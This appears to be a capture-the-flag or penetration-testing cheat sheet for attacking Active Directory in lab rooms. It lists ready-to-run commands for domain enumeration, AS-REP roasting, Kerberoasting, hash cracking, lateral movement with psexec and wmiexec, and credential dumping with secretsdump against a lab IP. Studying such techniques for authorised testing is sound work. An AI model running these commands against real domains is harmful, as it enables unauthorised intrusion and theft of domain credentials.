# Active Directory

**When you reach for this:** you have a domain, at least one credential or none, and you need a path to Domain Admin.

## Order of operations

1. Find the DC and the domain name.
2. Enumerate users, groups, shares, and the password policy.
3. Get one valid credential, by spraying, roasting or a readable share.
4. Collect BloodHound data and read the shortest path.
5. Follow the path: ACLs, Kerberos, delegation, local admin.
6. Move laterally only with a reason.

## Enumeration

```
nmap -sC -sV -p 53,88,135,139,389,445,464,593,636,3268,3389 10.10.10.10
enum4linux-ng -A 10.10.10.10
ldapsearch -x -H ldap://10.10.10.10 -s base namingcontexts
rpcclient -U '' -N 10.10.10.10
```

With any credential:

```
nxc smb 10.10.10.10 -u user -p 'password' --users --shares --groups
bloodhound-python -u user -p 'password' -d domain.local -ns 10.10.10.10 -c All
```

- `-ns` points at the DC as the DNS server, which Kerberos needs.
- `-c All` collects users, groups, computers, sessions and ACLs.

## Kerberos attacks

```
impacket-GetNPUsers domain.local/ -dc-ip 10.10.10.10 -usersfile users.txt -no-pass
```
AS-REP roasting. Accounts with pre-authentication disabled return a crackable blob with no credentials at all.

```
impacket-GetUserSPNs domain.local/user:password -dc-ip 10.10.10.10 -request
```
Kerberoasting. Any domain user may request a service ticket, and it is encrypted with the service account's hash.

Crack both offline with `hashcat -m 18200` for AS-REP and `-m 13100` for Kerberoast.

## Access and movement

```
impacket-psexec domain.local/user:password@10.10.10.10
impacket-wmiexec domain.local/user:password@10.10.10.10
impacket-secretsdump domain.local/user:password@10.10.10.10
xfreerdp /v:10.10.10.10 /u:user /d:domain.local
```

- `secretsdump` reads what the machine knows. On a DC with domain admin, it ends the engagement.
- `psexec` drops a service binary, which is loud and sometimes blocked. `wmiexec` is quieter.

## ACL abuse

BloodHound edges that matter: `GenericAll`, `WriteDACL`, `ForceChangePassword`, `AddMember`, `GenericWrite`. If you hold one over a privileged object, you can usually take it in one command. Read the edge, then choose the tool.

## Reading the output

- A domain name and DC hostname in SMB output is the first real win.
- Password policy from `enum4linux-ng` decides whether spraying is safe.
- BloodHound's shortest path tells you which credential you actually need. Get that one, not all of them.

## Traps

- Kerberos is time sensitive. A few minutes of clock skew breaks everything with confusing errors.
- Spraying without reading the lockout policy first.
- Collecting BloodHound data and never opening it.
- Treating the domain as one big Windows box. The target is the path, not the machine.

## Background

A domain centralises identity: one credential opens many doors, and one misconfigured permission chains into the next. That is why AD attacks are about paths rather than exploits, and why the graph matters more than any single tool.

## Room notes

<!-- Room-specific: domain name, DC, starting credentials, path taken. -->
- [Add per room]
